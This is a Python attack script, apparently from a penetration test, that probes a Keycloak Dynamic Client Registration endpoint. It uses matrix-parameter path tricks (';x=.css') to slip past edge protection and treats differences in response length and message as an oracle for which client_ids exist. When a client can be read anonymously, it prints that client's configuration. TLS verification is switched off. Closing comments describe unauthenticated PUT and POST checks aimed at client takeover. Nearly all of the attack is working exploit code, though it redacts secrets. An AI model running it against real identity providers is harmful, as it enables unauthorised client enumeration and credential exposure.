#!/usr/bin/env python3
# Keycloak DCR (clients-registrations) client 存在性 / 类型 oracle 探针
# 依据：task#31 / finding_id=1215（Keycloak 7.3.3.ga, /auth 前缀, 前置 Radware+Azion）
# 关联：kb keycloak-dcr-single-client-unauth-get-client-secret-matrix-w（200 分支 = 泄密本体）
#
# 原理：matrix 参数放行后，clients-registrations GET 对每个 client_id 返回固定字节数的 401：
#   401 ~607B "Failed to authenticate client"          -> client 存在且为机密型
#   401 ~657B "Not authorized to view client. ..."      -> client 不存在
#   200 ~2KB  JSON 含 client_secret                     -> 该 client 可匿名读取
#   400                                                 -> 名字含非法字符
# 用法：python3 keycloak_dcr_client_existence_oracle.py <HOST> <REALM> <CLIENT_ID> [CLIENT_ID...]
#   例：python3 keycloak_dcr_client_existence_oracle.py idp.example.com internet cli-web-a cli-ser-b
# 注意：原生 socket+TLS 直连，不走 requests/系统代理（边缘设备会在代理握手期阻断）。
#       不要加 --path-as-is 的替代物：本脚本手工拼原始请求行，路径不会被归一化。
import sys, socket, ssl, time, json

HOST, REALM = sys.argv[1], sys.argv[2]
CLIENTS = sys.argv[3:]
PORT = 443

# 判据阈值（先跑两个已知样本校正；不同 Keycloak 版本/语言包字节数会浮动）
LEN_EXISTS = 607
LEN_ABSENT = 657
TOL = 20

def raw_get(host, path):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_ciphers('DEFAULT@SECLEVEL=1')
    s = socket.create_connection((host, PORT), timeout=20)
    sock = ctx.wrap_socket(s, server_hostname=host)
    req = '\r\n'.join([
        'GET %s HTTP/1.1' % path,       # 原始路径，matrix 参数原样保留
        'Host: %s' % host,
        'Cookie: security=true',
        'Accept: application/json',
        'User-Agent: Mozilla/5.0',
        'Connection: close',
    ]) + '\r\n\r\n'
    sock.sendall(req.encode())
    buf = b''
    while True:
        try:
            chunk = sock.recv(65535)
        except Exception:
            break
        if not chunk:
            break
        buf += chunk
    sock.close()
    return buf.decode('latin-1', 'replace')

def parse(resp):
    head, _, body = resp.partition('\r\n\r\n')
    lines = head.split('\r\n')
    status = lines[0] if lines else ''
    clen = ''
    for ln in lines[1:]:
        if ln.lower().startswith('content-length:'):
            clen = ln.split(':', 1)[1].strip()
    return status, clen, body

def classify(status, clen, body):
    try:
        n = int(clen) if clen else len(body)
    except ValueError:
        n = len(body)
    if ' 200' in status:
        return 'READABLE(200)', n
    if ' 400' in status:
        return 'ABSENT(400 bad name)', n
    if ' 401' in status:
        if 'Failed to authenticate client' in body:
            return 'EXISTS(confidential)', n
        if 'Not authorized to view client' in body:
            return 'ABSENT', n
        return 'UNKNOWN-401', n
    return 'UNKNOWN', n

def main():
    base = '/auth/realms/%s/clients-registrations/openid-connect/' % REALM
    # 官方公开变体清单：matrix 参数 + 静态后缀
    variants = [';x=.css', '%3Bx%3D.css', ';a.css']
    for cid in CLIENTS:
        for v in variants:
            path = base + cid + v
            try:
                resp = raw_get(HOST, path)
            except Exception as e:
                print('[!] %-28s %-14s 连接失败: %s' % (cid, v, e))
                continue
            status, clen, body = parse(resp)
            verdict, n = classify(status, clen, body)
            print('[%s] %-28s %-14s %s len=%s' % (verdict, cid, v, status, n))
            if verdict.startswith('READABLE'):
                try:
                    j = json.loads(body)
                except Exception:
                    print('    ! 200 非 JSON，前 200B: %r' % body[:200])
                    continue
                print('    client_id=%s' % j.get('client_id'))
                print('    redirect_uris=%s' % (j.get('redirect_uris'),))
                print('    registration_client_uri=%s' % j.get('registration_client_uri'))
                if j.get('client_secret'):
                    # 红线：原值绝不出库
                    print('    client_secret=<REDACTED> (len=%d)' % len(j['client_secret']))
            elif verdict == 'UNKNOWN-401':
                print('    body: %r' % body[:160])
            time.sleep(2)   # 串行 + 间隔，别把边缘防爬打出拦截页

if __name__ == '__main__':
    if len(sys.argv) < 4:
        print('usage: %s HOST REALM CLIENT_ID [CLIENT_ID...]' % sys.argv[0])
        sys.exit(1)
    main()

# 写侧复核（只做一次，确认不报成「可接管」）：
#   PUT /auth/realms/<REALM>/clients-registrations/openid-connect/<CID>;x=.css
#     （零 token 与 Authorization: Basic base64(<CID>:<secret>) 两种都试）
#   期望：401 {"error":"invalid_token","error_description":"Not authorized to update client. Maybe missing token or bad token type."}
#   匿名 POST 注册：若 400 insufficient_scope "Max Clients Limit" ... max N clients per realm → realm 满额